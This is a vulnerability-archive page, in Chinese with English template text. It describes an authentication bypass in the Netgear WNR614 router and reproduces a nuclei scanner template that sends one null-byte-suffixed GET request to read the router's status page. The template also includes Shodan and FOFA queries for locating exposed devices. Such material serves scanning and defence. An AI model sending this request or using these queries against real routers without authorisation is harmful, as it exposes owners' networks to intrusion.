---
title: 'netgear-wnr614-auth-bypass: Netgear WNR614 - Improper Authentication'
cve: ''
severity: 高危
type: ''
vendor: netgear
product: Netgear WNR614
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/netgear/netgear-wnr614-auth-bypass.yaml
biupoc_url: https://poc.biu.life/ti/E2dy8agkEywFMobFEBkLcI6gY-Ww3rCLuGc5cnxyVyW0Zti_JFWe8EBHOEyDKwcv4GFG8aRrI1A5OvNi0yrDF5bZoJjXcoJijhA0EkOc0-Yl4QKHgQ
references:
- https://redfoxsec.com/blog/security-advisory-multiple-vulnerabilities-in-netgear-wnr614-router/
- https://nvd.nist.gov/vuln/detail/CVE-2024-36787
- https://www.bleepingcomputer.com/news/security/netgear-wnr614-flaws-allow-device-takeover-no-fix-available/
- https://www.securityweek.com/multiple-vulnerabilities-plague-discontinued-netgear-wnr614-routers/
- https://github.com/runZeroInc/nuclei-templates/blob/main/http/vulnerabilities/netgear/netgear-wnr614-auth-bypass.yaml
- https://redfoxsecurity.medium.com/security-advisory-multiple-vulnerabilities-in-netgear-wnr614-router-6a4def8b794f
- https://github.com/threat9/routersploit/blob/master/routersploit/modules/exploits/routers/netgear/n300_auth_bypass.py
- https://cyberfraudcentre.com/multiple-critical-vulnerabilities-discovered-in-netgear-wnr614-router
- https://github.com/Shuanunio/CVE_Requests/blob/main/Netgear/WNR614/ACL%20bypass%20Vulnerability%20in%20Netgear%20WNR614.md
---

# netgear-wnr614-auth-bypass: Netgear WNR614 - Improper Authentication

> 数据来源：[BiuPoC](https://poc.biu.life/ti/E2dy8agkEywFMobFEBkLcI6gY-Ww3rCLuGc5cnxyVyW0Zti_JFWe8EBHOEyDKwcv4GFG8aRrI1A5OvNi0yrDF5bZoJjXcoJijhA0EkOc0-Yl4QKHgQ) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Netgear WNR614
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

A vulnerability in the Netgear WNR614 router permits unauthorized individuals to bypass the authentication. When adding "%00currentsetting.htm" to the the requested url, it will be recognized as passing the authentication.

## PoC

```yaml
id: netgear-wnr614-auth-bypass

info:
  name: Netgear WNR614 - Improper Authentication
  author: ritikchaddha
  severity: high
  description: |
    A vulnerability in the Netgear WNR614 router permits unauthorized individuals to bypass the authentication. When adding "%00currentsetting.htm" to the the requested url, it will be recognized as passing the authentication.
  reference:
    - https://github.com/Shuanunio/CVE_Requests/blob/main/Netgear/WNR614/assets/image-20241210153405727.png
    - https://github.com/Shuanunio/CVE_Requests/blob/main/Netgear/WNR614/ACL%20bypass%20Vulnerability%20in%20Netgear%20WNR614.md
  classification:
    cvss-metrics: CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:N/A:N
    cvss-score: 7.5
    cwe-id: CWE-200
  metadata:
    verified: true
    max-request: 1
    vendor: Netgear
    product: WNR614
    shodan-query: http.title:"WNR614"
    fofa-query: title="NETGEAR WNR614"
  tags: cve,cve2024,netgear,router,exposure,wnr614,unauth,vuln

http:
  - method: GET
    path:
      - "{{BaseURL}}/RST_status.htm%00currentsetting.htm"

    matchers:
      - type: dsl
        dsl:
          - 'contains_all(body, "Router Information", "Show Statistics", "Internet Port")'
          - 'status_code == 200'
        condition: and
# digest: 4b0a004830460221009aa86080592e79716bffc2f02322e81978dcc6e57423e96e1669c41f5302355e0221008199e369c140f1a4acec96794050daa2efd7964198855deec2b31a60f351c214:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_netgear-wnr614-auth-bypass-netgear-wnr614-improper-authentication.yaml`](../../pocs/2025/2025_netgear-wnr614-auth-bypass-netgear-wnr614-improper-authentication.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/netgear/netgear-wnr614-auth-bypass.yaml
- https://redfoxsec.com/blog/security-advisory-multiple-vulnerabilities-in-netgear-wnr614-router/
- https://nvd.nist.gov/vuln/detail/CVE-2024-36787
- https://www.bleepingcomputer.com/news/security/netgear-wnr614-flaws-allow-device-takeover-no-fix-available/
- https://www.securityweek.com/multiple-vulnerabilities-plague-discontinued-netgear-wnr614-routers/
- https://github.com/runZeroInc/nuclei-templates/blob/main/http/vulnerabilities/netgear/netgear-wnr614-auth-bypass.yaml
- https://redfoxsecurity.medium.com/security-advisory-multiple-vulnerabilities-in-netgear-wnr614-router-6a4def8b794f
- https://github.com/threat9/routersploit/blob/master/routersploit/modules/exploits/routers/netgear/n300_auth_bypass.py
- https://cyberfraudcentre.com/multiple-critical-vulnerabilities-discovered-in-netgear-wnr614-router
- https://github.com/Shuanunio/CVE_Requests/blob/main/Netgear/WNR614/ACL%20bypass%20Vulnerability%20in%20Netgear%20WNR614.md
